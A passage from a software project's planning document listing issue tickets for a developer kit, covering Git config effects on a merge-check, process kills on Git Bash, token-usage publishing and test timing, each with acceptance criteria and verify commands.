`/proc/PID/exename` outside `/usr/bin` and `/bin`); when it cannot be told, the process is treated as native, `kit_latest_ask` has a copy of the same kill over a `git ls-remote`: it gets the same rule, what must not change: Linux and macOS send the same signals in the same order; no new process in the hook's foreground, nor in a job that ends within its limit; a killed flush still leaves no clone and its lines are published once, the comment over the UAK-438 probe in test_hook_session_start_clones.py says "nothing in the kit reaches the step's own shell": it is put right with what the test showed. The probe stays, and its first line also prints the PID of the dead parent at the top of the chain; the watcher prints one line if a process with that PID appears. No case of that file changes
- **Tests:** an_orphan_shell_with_a_reused_parent_pid_survives_the_kill, a_native_git_past_its_limit_is_gone, a_native_process_gets_no_msys_signal, posix_signals_are_the_same
- **Verify:** `python3 kit/.uak/tests/test_kill_tree_native_windows.py && python3 kit/.uak/tests/test_hook_session_start_clones.py && python3 kit/.uak/tests/test_hook_session_start_locks.py`
- **Next step:** write `an_orphan_shell_with_a_reused_parent_pid_survives_the_kill` and run it alone on a Windows runner against main's `start_kill_tree`; touch the hook only after it is red

## UAK-491 · The check that finds work already on main reads the task's files the same whatever the user's Git config says

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-405
- **Paths:** kit/.uak/bin/lib/review-merge.sh#integrated_outside_check, kit/.uak/docs/WHY.md#new:row:UAK-491, kit/.uak/tests/test_outside_git_config.py, kit/.uak/tests/timings/test_outside_git_config.txt
- **Reads:** kit/.uak/bin/lib/done.sh#integrate_mutate, kit/.uak/tests/test_integrate_outside_cost.py, kit/.uak/tests/test_integrate_truthful.py
- **Test-First:** yes
- **Acceptance:** what was seen, in the review of UAK-405 on 2026-12-23 (the `git log` line is the same on main): with `log.showSignature=true` in the user's config and a signed commit, the text of the signature joins the name of the commit's first file in the list of `git log --name-only -z`. That name is on neither side, "absent on both sides" is a match, and `uak integrate` recorded approved work that never landed as INTEGRATED (`outside:content:1`), what was seen, in the function alone: with `diff.ignoreSubmodules=all` a submodule change that did not land is left out of the list, so it is never compared, after: with each of the two settings, alone and together, given in the global config and in the repository's, work that did not land is refused with the name of its file, and work that landed is recorded. The signed commit of the test carries a signature the test makes itself, with no key of the user and no network, the candidate for the fix is `--no-show-signature --ignore-submodules=none` on that `git log`; it was not tried. The hand-in lists every other setting of Git that can change what the Git commands of this function print or answer (`log.*`, `diff.*`, `core.*`, `submodule.*`, attributes and replace refs included), with what was run for each; one that gives a false yes is closed here too, what must not change: `RM_PROOF` and `RM_REASON` of every case of test_integrate_outside_cost.py, test_integrate_truthful.py and test_integrate_outside_rows.py, which pass unchanged, and the number of git processes, the merge goes to the human (review-merge.sh is the merge gate's library)
- **Tests:** a_signed_commit_with_signatures_shown_is_no_false_yes, a_submodule_change_is_compared_whatever_the_config, integrate_refuses_unlanded_signed_work, landed_work_is_still_recorded
- **Verify:** `python3 kit/.uak/tests/test_outside_git_config.py && python3 kit/.uak/tests/test_integrate_outside_cost.py && python3 kit/.uak/tests/test_integrate_truthful.py && python3 kit/.uak/tests/test_integrate_outside_rows.py`
- **Next step:** write `a_signed_commit_with_signatures_shown_is_no_false_yes` and see it red on the function as UAK-405 leaves it

## The tasks

| ID | Title | Priority | Estimate | Waits for | Model |
|---|---|---|---|---|---|
| UAK-485 | The guard's bound on what it reads; no square under bash 3.2 | P0 | 5 h | after UAK-376 | strong |
| UAK-486 | The gate's candidate has node_modules of its own | P0 | 6 h | after UAK-350 | strong |
| UAK-487 | bash 3.2 and the one-true-awk on a pull request | P1 | 4 h | - | normal |
| UAK-488 | The UAK_ names an agent's command cannot set | P1 | 3 h | after UAK-485, UAK-376, UAK-387 | strong |
| UAK-489 | `done` refuses when it could not read the tests | P1 | 3 h | after UAK-400, UAK-482 | strong |
| UAK-490 | On Git Bash the hook never sends a signal to a native git | P1 | 4 h | - | strong |
| UAK-491 | The user's Git config cannot make unlanded work look landed | P1 | 3 h | after UAK-405 | strong |

The merge of UAK-485, UAK-486, UAK-488 and UAK-491 goes to the human (they change what the guard refuses, what the gate
runs and what counts as merged).

## Not planned

- The installer's `git fetch` with no total bound, and test_install_choice on the network: that is UAK-476, published
  and free (a bound of 60 s with its child processes, `UAK_EXTERNAL_SKILLS=off` in `Case.env`). Seen
  again on 2026-12-23: a local listener that accepts and never answers TLS held `git fetch` with the installer's own
  options (`http.lowSpeedTime=30`) for the 45 s it was given. It waits only for UAK-462, which holds install.sh. One
  thing its text did not know: the hang of test_install_choice on macOS of 2026-12-22 was UAK-462's own, and is fixed.
- `guard_rules` finds its rules in less time: measured, not the cause. With the search replaced by a fixed list a call
  of the guard takes 22.1 to 22.3 ms instead of 22.7 to 23.3 (`git status`, 100 calls, twice): about 1 ms. The
  test makes about 3,700 calls, so the search is about 4 of its 205 to 219 s; the rest is 3,700 starts of a guard that
  bash parses whole each time. With UAK-376 a call costs 3.5 ms more (30.5 against 26.9 ms), of which the search is a
  part not measured. What would help the test is fewer calls or two files, a task on a test, after UAK-376.
- UAK-473 stays: the clock in the loops is what stops linear work under UAK-485's limits. Its cap of 262,144 bytes is
  not needed any more (see below).
- The virtualenv of the checkout on the gate's PATH (UAK-486, not promised): no harm was seen.

## To publish

Before or with this plan, UAK-473 needs an amend, or two tasks promise two different caps: its `Depends on` gains
UAK-485; the criterion "after, the size" (262,144 bytes) goes, with the test `an_oversized_command_is_refused_before_any_rule`
and the sentence on 262,145 bytes; the rest stays. UAK-475 already waits for UAK-473. Nobody has claimed UAK-473.

```
UAK_HUMAN=NAME bash .uak/bin/uak plan docs/plans/v71-urgent.md --check
UAK_HUMAN=NAME bash .uak/bin/uak plan docs/plans/v71-urgent.md
```

## UAK-492 · The black box switch also stops the token publish, and no path of the machine is published (follow-up of UAK-352)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-352
- **Follow-up of:** UAK-352
- **Paths:** kit/.uak/bin/bb#publish, kit/.uak/bin/tokens#publish_rows, kit/.uak/tests/test_claims_signer_identity.py, kit/.uak/tests/timings/test_claims_signer_identity.txt
- **Freeze-Allowed:** no
- **Acceptance:**
  - The black box switch also stops the token publish, and no path of the machine is published
- **Verify:** `python3 kit/.uak/tests/test_claims_signer_identity.py && python3 kit/.uak/tests/test_tokens_publish_reach.py`

## UAK-493 · The tag timing case bounds the time by the machine's speed, not by one fixed second (follow-up of UAK-381)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-381
- **Follow-up of:** UAK-381
- **Paths:** kit/.uak/bin/lib/trailers.sh, kit/.uak/tests/test_trailers_more_shapes.py, kit/.uak/tests/timings/test_trailers_more_shapes.txt
- **Freeze-Allowed:** no
- **Acceptance:**
  - The tag timing case bounds the time by the machine's speed, not by one fixed second
- **Verify:** `python3 kit/.uak/tests/test_trailers_more_shapes.py && python3 kit/.uak/tests/test_commit_msg_trailers.py`

## UAK-494 · The guard reads what follows a quoted here-document whose last line ends in a backslash (follow-up of UAK-327)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-327
- **Follow-up of:** UAK-327
- **Paths:** kit/.uak/bin/guard#check_bash,#new:hooks_path_off, kit/.uak/tests/test_guard_hooks_path.py, kit/.uak/tests/timings/test_guard_hooks_path.txt
- **Freeze-Allowed:** no
- **Acceptance:**
  - The guard reads what follows a quoted here-document whose last line ends in a backslash
- **Verify:** `python3 kit/.uak/tests/test_guard_hooks_path.py && python3 kit/.uak/tests/test_guard_command_words.py`

## UAK-495 · The transaction clone follows no link that claims holds, and fetches no tags (follow-up of UAK-491)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-491
- **Follow-up of:** UAK-491
- **Paths:** kit/.uak/bin/lib/review-merge.sh#integrated_outside_check, kit/.uak/docs/WHY.md#new:row:UAK-491, kit/.uak/tests/test_outside_git_config.py, kit/.uak/tests/timings/test_outside_git_config.txt
- **Freeze-Allowed:** no
- **Acceptance:**
  - The transaction clone follows no link that claims holds, and fetches no tags
- **Verify:** `python3 kit/.uak/tests/test_outside_git_config.py && python3 kit/.uak/tests/test_integrate_outside_cost.py && python3 kit/.uak/tests/test_integrate_truthful.py && python3 kit/.uak/tests/test_integrate_outside_rows.py`

## UAK-496 · What adoption says and does is true for the three shapes of project the end-to-end test plays (follow-up of UAK-342)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-342
- **Follow-up of:** UAK-342
- **Paths:** kit/.uak/bin/deploy, kit/.uak/bin/lib/smoke-init.sh#smoke_detect, kit/.uak/tests/test_deploy_express_vite.py, kit/.uak/tests/timings/test_deploy_express_vite.txt
- **Freeze-Allowed:** no
- **Acceptance:**
  - What adoption says and does is true for the three shapes of project the end-to-end test plays
- **Verify:** `python3 kit/.uak/tests/test_deploy_express_vite.py && python3 kit/.uak/tests/test_v59.py`

## UAK-497 · The way out for an AI trailer line keeps every tree as it is, merges included (follow-up of UAK-467)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-467
- **Follow-up of:** UAK-467
- **Paths:** kit/.uak/bin/lib/trailers.sh#trailers_scan_revs,#TRAILERS_AWK, kit/.uak/tests/test_trailers_author_identity.py, kit/.uak/tests/timings/test_trailers_author_identity.txt, kit/.uak/bin/lib/trailers.sh#trailers_pre_push
- **Freeze-Allowed:** no
- **Acceptance:**
  - The way out for an AI trailer line keeps every tree as it is, merges included
- **Verify:** `python3 kit/.uak/tests/test_trailers_author_identity.py`

## UAK-498 · The team's hooks of every name keep running, and nothing long, nested or before the first task opens the base (follow-up of UAK-339)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-339
- **Follow-up of:** UAK-339
- **Paths:** kit/.githooks/pre-commit, kit/.githooks/pre-push, kit/.githooks/commit-msg, kit/.uak/bin/lib/own-hooks.sh, kit/.uak/tests/test_hooks_chain_own.py, kit/.uak/tests/timings/test_hooks_chain_own.txt
- **Freeze-Allowed:** no
- **Acceptance:**
  - The team's hooks of every name keep running, and nothing long, nested or before the first task opens the base
- **Verify:** `python3 kit/.uak/tests/test_hooks_chain_own.py && python3 kit/.uak/tests/test_v41.py`

## UAK-499 · Close the wizard, pressed while an action runs, can be pressed again when it ends (follow-up of UAK-426)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-426
- **Follow-up of:** UAK-426
- **Paths:** kit/.uak/tests/test_setup_guide.py#flow_has_the_ten_screens, kit/.uak/tests/timings/test_setup_guide.txt, kit/.uak/tests/test_setup_guide.py#measured
- **Freeze-Allowed:** no
- **Acceptance:**
  - Close the wizard, pressed while an action runs, can be pressed again when it ends
- **Verify:** `python3 kit/.uak/tests/test_setup_guide.py`

## UAK-500 · bb and tokens --publish write to the branch claims-box only, whatever links the branch holds (follow-up of UAK-443)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-443
- **Follow-up of:** UAK-443
- **Paths:** kit/.uak/bin/bb, kit/.uak/bin/tokens, kit/.uak/docs/BLACKBOX.md, kit/.uak/docs/CLI.md#new:row:claims-box, kit/.uak/tests/test_bb_flush_no_hooks.py, kit/.uak/tests/test_blackbox_wording_install.py, kit/.uak/tests/test_command_ledger.py, kit/.uak/tests/test_hook_session_start_clones.py, kit/.uak/tests/test_hooks_not_loaded.py, kit/.uak/tests/test_tokens_coverage.py, kit/.uak/tests/test_tokens_pause_said.py, kit/.uak/tests/test_tokens_switch.py, kit/.uak/tests/test_v41.py, kit/.uak/tests/test_v42.py, kit/.uak/tests/test_v5.py, kit/.uak/tests/test_claims_signer_identity.py, kit/.uak/tests/test_tokens_elsewhere.py, kit/.uak/tests/test_box_branch_writers.py, kit/.uak/tests/timings/test_box_branch_writers.txt, kit/.uak/tests/test_hook_session_start_locks.py#FIXED
- **Freeze-Allowed:** no
- **Acceptance:**
  - bb and tokens --publish write to the branch claims-box only, whatever links the branch holds
- **Verify:** `python3 kit/.uak/tests/test_box_branch_writers.py`

## UAK-501 · What landed with an approved task and was not in its approved commit is recorded as unreviewed on the gated path too (follow-up of UAK-358)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-358
- **Follow-up of:** UAK-358
- **Paths:** kit/.uak/bin/lib/done.sh#integrate_mutate,#integrate_name_unreviewed, kit/.uak/tests/test_integrate_base_merges.py, kit/.uak/tests/timings/test_integrate_base_merges.txt
- **Freeze-Allowed:** no
- **Acceptance:**
  - What landed with an approved task and was not in its approved commit is recorded as unreviewed on the gated path too
- **Verify:** `python3 kit/.uak/tests/test_integrate_base_merges.py && python3 kit/.uak/tests/test_integrate_unreviewed.py && python3 kit/.uak/tests/test_integrate_on_main.py`

## UAK-502 · Small texts of the kit that said something untrue, and two places that let something through (follow-up of UAK-457)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-457
- **Follow-up of:** UAK-457
- **Paths:** kit/.uak/bin/tokens#publish_rows, kit/.uak/bin/lib/review-merge.sh#rm_gate_log, kit/.uak/tests/test_claims_no_local_paths.py, kit/.uak/tests/timings/test_claims_no_local_paths.txt, kit/.uak/bin/tokens#coverage,#new:root_id, kit/.uak/tests/test_v43.py#merge_gate_finds_venv_and_explains_scope, kit/.uak/tests/test_gate_reasons_way_out.py#MAIN_GATE_LOG, install.sh#block:blackbox-text
- **Freeze-Allowed:** no
- **Acceptance:**
  - Small texts of the kit that said something untrue, and two places that let something through
- **Verify:** `python3 kit/.uak/tests/test_claims_no_local_paths.py`

## UAK-503 · The slowest test files run their independent scenes three at a time (follow-up of UAK-493)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-493
- **Follow-up of:** UAK-493
- **Paths:** kit/.uak/tests/test_trailers_more_shapes.py#a_tag_of_megabytes_costs_no_more_than_its_text
- **Freeze-Allowed:** no
- **Acceptance:**
  - The slowest test files run their independent scenes three at a time
- **Verify:** `python3 kit/.uak/tests/test_trailers_more_shapes.py --case a_tag_of_megabytes_costs_no_more_than_its_text`

## UAK-504 · The design picker's test: the time macOS measured after UAK-503 (follow-up of UAK-503)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-503
- **Follow-up of:** UAK-503
- **Paths:** kit/.uak/tests/test_merge_train.py, kit/.uak/tests/test_merge_one_commit_less.py, kit/.uak/tests/test_merger_role.py, kit/.uak/tests/test_integrate_unreviewed.py, kit/.uak/tests/test_inbox_mark_local.py, kit/.uak/tests/test_done_base_ref.py, kit/.uak/tests/test_adopt_setup_commit.py, kit/.uak/tests/test_adopt_setup_edits.py, kit/.uak/tests/test_done_gate_preview.py, kit/.uak/tests/test_merge_push_reason.py, kit/.uak/tests/timings/test_merge_train.txt, kit/.uak/tests/timings/test_merge_one_commit_less.txt, kit/.uak/tests/timings/test_merger_role.txt, kit/.uak/tests/timings/test_integrate_unreviewed.txt, kit/.uak/tests/timings/test_done_base_ref.txt, kit/.uak/tests/timings/test_adopt_setup_edits.txt, kit/.uak/tests/timings/test_done_gate_preview.txt, kit/.uak/tests/timings/test_merge_push_reason.txt, kit/.uak/bin/lib/gallery_pick.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - The design picker's test: the time macOS measured after UAK-503
- **Verify:** `python3 kit/.uak/tests/test_ci_shards.py && python3 kit/.uak/tests/test_ci_timings.py && python3 kit/.uak/tests/test_merger_role.py && python3 kit/.uak/tests/test_design_pick.py`
## UAK-505 · A publish of tokens keeps the rows of the tasks that left its window, and the dashboard reads the older file too

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** none
- **Paths:** kit/.uak/bin/tokens#publish_rows,#new:kept_rows, kit/.uak/bin/lib/dash.py#snapshot, kit/.uak/docs/WHY.md#new:row:UAK-505, kit/.uak/tests/test_tokens_kept_rows.py, kit/.uak/tests/timings/test_tokens_kept_rows.txt
- **Reads:** kit/.uak/bin/tokens#scan_local,#fold,#plain_rows,#team_rows,#report, kit/.uak/bin/lib/box.sh, kit/.uak/bin/lib/status.sh, kit/.uak/tests/test_tokens_window.py, kit/.uak/tests/test_tokens_publish_reach.py, kit/.uak/tests/test_tokens_coverage.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-30, main b060a8021): `uak tokens --publish` writes claims-box:tokens/MACHINE.md from the scan of the last 30 days alone and replaces the file (its header says "one file per machine, replaced"). The harness deletes its transcripts after about 30 days (the oldest one on the machine was 18 days old), so a later scan cannot bring an older task back. The file published that day held 261 of the 454 tasks of the project; the file of the same machine still on the branch claims (stamped 2026-12-15) holds 107 of the missing 193, and the dashboard drops it: for a token file on both branches `snapshot` of dash.py keeps only the newer one, after, the publish: before writing, `publish_rows` reads the machine's own file as it is published now (claims-box, and the one on claims when claims-box has none or lacks a task), and the new file holds, for every task that is not `main`: each row of the new scan, and each published row whose key (task, harness, model, scope, step) the new scan does not have. Where both have the key, the row with the larger sum of its four counts stays (a task that is half out of the window never goes down). The rows of `main` are the new scan's alone, after, the file says what it is: its first line keeps the form `# Tokens · machine M · updated STAMP · …` that dash.py and status.sh read, and one more line says that rows of tasks are kept from earlier publishes and `main` is the last N days. A kept row is byte for byte the published one; a published line that is not a row of the known form (a wrong count of fields, a count that is not a number, a key with a control byte) is dropped, never copied, after, the dashboard: for a token file of one machine on both branches, `snapshot` reads the rows of both under the same rule (per key the larger; `main` from the newer file alone), so the 107 tasks show their tokens again without anyone publishing, a failed read of the earlier file (no remote, no branch, no file) is not a failed publish: the scan alone is published, as today, and the black box line of a failed publish is unchanged, `uak tokens`, `--team`, `--by`, `--since`, `--json` and `--budget-check` print what they print on main for a file without kept rows; the publish costs at most one more `git fetch` of the two branches and no process per row, every case of test_tokens_window.py, test_tokens_publish_reach.py and test_tokens_coverage.py passes unchanged
- **Tests:** a_task_out_of_the_window_keeps_its_rows, a_task_half_in_the_window_never_goes_down, main_is_the_new_scan_alone, a_line_that_is_no_row_is_not_copied, the_dashboard_reads_both_branches, no_earlier_file_publishes_the_scan
- **Verify:** `python3 kit/.uak/tests/test_tokens_kept_rows.py && python3 kit/.uak/tests/test_tokens_window.py && python3 kit/.uak/tests/test_tokens_publish_reach.py`
- **Next step:** `publish_rows` of kit/.uak/bin/tokens (where it writes `tokens/$(machine).md` into the fresh clone of claims-box: the earlier file is already there), then the `tokens/` branch of `snapshot` in kit/.uak/bin/lib/dash.py
